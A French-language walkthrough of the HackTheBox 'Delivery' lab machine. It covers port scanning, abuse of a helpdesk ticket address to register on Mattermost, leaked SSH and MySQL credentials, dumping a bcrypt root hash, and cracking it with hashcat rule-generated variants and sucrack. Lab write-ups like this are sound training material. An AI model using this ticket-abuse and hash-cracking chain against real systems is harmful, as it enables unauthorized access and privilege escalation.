---
description: >-
  Delivery HackTheBox Easy Linux machine writeup covering Virtual Hosting enumeration, abusing Support Ticket System, Access to MatterMost, and information leakage, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Delivery HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Delivery" %}

{% hint style="warning" %}
**Skills:**

* Virtual Hosting Enumeration
* Abusing Support Ticket System
* Access to MatterMost
* Information Leakage
* Database Enumeration - MYSQL
* Cracking Hashes
* Playing with hashcat rules in order to create passwords
* Playing with sucrack to find out a user's password
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{1C1F20B5-D840-4482-B0D2-8A05EADEA5E0}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (750).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.222 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{91218D2F-9795-451B-A2D3-A7DA3C8D2E7B}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80,8085)

<figure><img src="../../../.gitbook/assets/{C0B865A9-8259-4251-8974-92367092021F}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,8065 10.10.10.222 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (751).png" alt=""><figcaption></figcaption></figure>

### Port 80:

<figure><img src="../../../.gitbook/assets/{7E0DE2F5-EC9E-4BD4-91C5-B604E84601EC}.png" alt=""><figcaption></figcaption></figure>

**Identification des informations avec WhatWeb :**

L'exécution de WhatWeb nous révèle un utilisateur **jane** avec l'adresse email **jane@untitled.tld**.

```bash
whatweb 10.10.10.222
```

<figure><img src="../../../.gitbook/assets/{A379B407-C232-4203-BE82-1B31B7164832}.png" alt=""><figcaption></figcaption></figure>

Nous trouvons également un domaine **delivery.htb** et un sous-domaine **helpdesk.delivery.htb**.

<figure><img src="../../../.gitbook/assets/image (752).png" alt="" width="563"><figcaption></figcaption></figure>

**Configuration du fichier /etc/hosts**

Nous ajoutons l'adresse IP de la cible à notre fichier `/etc/hosts` pour faciliter les résolutions DNS locales.

<figure><img src="../../../.gitbook/assets/{929EEA18-AAD2-4AF3-A7A0-BDD4BF829C7A}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Support Center - HelpDesk :**

Le sous-domaine `helpdesk.delivery.htb` permet de créer des tickets d'assistance. Nous essayons de créer un compte avec les informations suivantes :

<figure><img src="../../../.gitbook/assets/{D0BF59CE-783B-4519-9920-BFD438BE8AC4}.png" alt=""><figcaption></figcaption></figure>

**Ouverture d'un ticket**

* `jordan@delivery.com`

<figure><img src="../../../.gitbook/assets/{E9D3738A-F8BD-442F-A91B-AD3077C4FDAA}.png" alt=""><figcaption></figcaption></figure>

Un nouveau ticket est ouvert, et nous recevons un email contenant un identifiant :

* **Email** : 7990131@delivery.htb
* **Identifiant du ticket** : 7990131

<figure><img src="../../../.gitbook/assets/{744DC8C7-DE38-4AE0-8091-C986BC92526A}.png" alt=""><figcaption></figcaption></figure>

Lors de la vérification du ticket, nous utilisons notre propre adresse email (**jordan@delivery.com**), bien que nous ne l'ayons pas créée, ainsi que le numéro du ticket reçu (**7990131**).

<figure><img src="../../../.gitbook/assets/image (754).png" alt=""><figcaption></figcaption></figure>

Cela nous permet d'accéder à la boîte mail associée.

<figure><img src="../../../.gitbook/assets/{F765C4C1-6CC7-4158-8A2F-8BFD11836AE4}.png" alt=""><figcaption></figcaption></figure>

### Port 8065 - Mattermost

**Découverte de Mattermost :**

Le port **8065** héberge un CMS **Mattermost**.

<figure><img src="../../../.gitbook/assets/{74803BDD-4207-423C-8AC2-DD0756456E5B}.png" alt=""><figcaption></figcaption></figure>

**Tentative de création de compte :**

Nous tentons de créer un compte, nous utilisons alors l'adresse email : 7990131@delivery.htb nom : jordan1 password Jordan1234#

<figure><img src="../../../.gitbook/assets/{08E0C8B3-F7E1-43BA-B28A-8CAAA206B347}.png" alt=""><figcaption></figcaption></figure>

Nous recevons un message de vérification contenant un **token** pour activer le compte :

<figure><img src="../../../.gitbook/assets/{F545C6A6-80E3-49A4-BC01-CCDCEEC92F19}.png" alt="" width="563"><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```
http://delivery.htb:8065/do_verify_email?token=hs36amqfpkm3hcguxsmrton83e7a9k7xp595rga6zhwzd35awf1krpftfqink3go&email=7990131%40delivery.htb 
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{0231EB37-8E78-4441-AEC8-73D3796A5582}.png" alt=""><figcaption></figcaption></figure>

Après validation, nous nous connectons avec nos identifiants et accédons au **panel de gestion** de Mattermost.

<figure><img src="../../../.gitbook/assets/{9A62E0C9-F9A7-4243-AB2C-A76090AC0618}.png" alt=""><figcaption></figcaption></figure>

**Récupération d’identifiants**

Dans la section **"Switch Channels"**, nous trouvons un message contenant un identifiant et un mot de passe :

* **Nom d'utilisateur** : maildeliverer
* **Mot de passe** : Youve\_G0t\_Mail!

<figure><img src="../../../.gitbook/assets/image (755).png" alt=""><figcaption></figcaption></figure>

Nous tentons alors une connexion SSH avec ces identifiants :

```bash
ssh maildeliverer@delivery.htb
```

<figure><img src="../../../.gitbook/assets/{508B9289-B626-4B26-8F8B-41372EE0148E}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{53F43C13-99E5-4DE3-8182-78E8398EAD51}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

Nous allons à la racine du système, dans le dossier `/var/www/html/osticket`, et nous filtrons par le mot **password** :

```bash
grep -ir "password"
```

Nous ne trouvons rien d’intéressant.

Nous allons maintenant chercher des informations pour **Mattermost** en filtrant les processus en cours :

```bash
ps -faux
```

<figure><img src="../../../.gitbook/assets/{5CC7E834-B210-45C9-9EF2-31FCC3A089A5}.png" alt=""><figcaption></figcaption></figure>

Nous repérons que Mattermost est installé dans `/opt` et trouvons un fichier **config.json**.

<figure><img src="../../../.gitbook/assets/image (745).png" alt=""><figcaption></figcaption></figure>

En l’ouvrant, nous découvrons des identifiants pour la base de données SQL :

<figure><img src="../../../.gitbook/assets/image (746).png" alt=""><figcaption></figcaption></figure>

* Username: `mmuser`
* Password: `Crack_The_MM_Admin_PW`

### Connexion à MySQL

Nous utilisons ces identifiants pour nous connecter à la base de données :

```bash
mysql -u mmuser -p
```

Nous listons les bases de données :

```sql
show databases;
use mattermost
```

<figure><img src="../../../.gitbook/assets/image (747).png" alt="" width="563"><figcaption></figcaption></figure>

Nous listons les tables disponibles et décrivons la structure de la table **Users** :

```sql
show tables;
describe Users;
```

<figure><img src="../../../.gitbook/assets/image (748).png" alt=""><figcaption></figcaption></figure>

Enfin, nous sélectionnons les colonnes **Username** et **Password** :

```sql
select Username, Password from Users;
```

Nous trouvons alors le **hash du mot de passe de root:**

`$2a$10$VM6EeymRxJ29r8Wjkr8Dtev0O.1STWb4.4ScG.anuu7v0EFJwgjjO`

<figure><img src="../../../.gitbook/assets/image (749).png" alt=""><figcaption></figcaption></figure>

### 1. Brute Force - Hash

Nous utilisons **hashid** pour identifier le type de hash :

```bash
hashid hash
```

<figure><img src="../../../.gitbook/assets/{1694F1C2-3C17-42FB-9D7D-9BF0B3B59F4C}.png" alt=""><figcaption></figcaption></figure>

On constate que c'est **bcrypt**.

Avec **John the Ripper**, nous allons lancer une attaque par force brute en spécifiant le format **bcrypt** :

```bash
john --format=bcrypt hash -w /usr/share/wordlists/rockyou.txt
```

Cependant, cela ne fonctionne pas avec **rockyou.txt**, aucun mot de passe n'est trouvé.

<figure><img src="../../../.gitbook/assets/{38E73751-9A32-4FF2-8775-74B6670BA6A1}.png" alt=""><figcaption></figcaption></figure>

En observant le chat du groupe, nous remarquons qu'ils disent directement que le mot de passe **"PleaseSubscribe!"** est réutilisé. Ce mot de passe n'apparaît pas dans **rockyou.txt**, mais un hacker pourrait utiliser **hashcat** pour générer des variantes.

<figure><img src="../../../.gitbook/assets/{E041B89E-F414-4042-9D2A-D44922A37A3B}.png" alt=""><figcaption></figcaption></figure>

### Password Variants - Hashcat

**Génération de variantes avec Hashcat**

Avec **hashcat**, nous allons créer des variantes du mot de passe :

```bash
hashcat --stdout -r /usr/share/hashcat/rules/best64.rule password
```

<figure><img src="../../../.gitbook/assets/image (741).png" alt=""><figcaption></figcaption></figure>

Nous allons ensuite tenter de cracker le hash en utilisant **hashcat** et le nouveau dictionnaire :

```bash
hashcat -m 3200 -a 0 hash passwords
```

Le mot de passe trouvé est : **PleaseSubscribe!21**

<figure><img src="../../../.gitbook/assets/image (742).png" alt=""><figcaption></figcaption></figure>

### 2. Brute Force sur "su" - sucrack

Nous allons lancer une attaque contre **su** :

```bash
sucrack -w 20 -u root passwords
```

<figure><img src="../../../.gitbook/assets/{13E1E46B-97BA-494D-A41B-77447BA3BFCB}.png" alt=""><figcaption></figcaption></figure>

Il nous indique que le mot de passe est bien : **PleaseSubscribe!21**

Nous réussissons à nous connecter en tant que **root**.

<figure><img src="../../../.gitbook/assets/image (743).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (744).png" alt="" width="530"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{C516A959-09B3-4DAB-B667-FB312770BC66}.png" alt="" width="498"><figcaption></figcaption></figure>
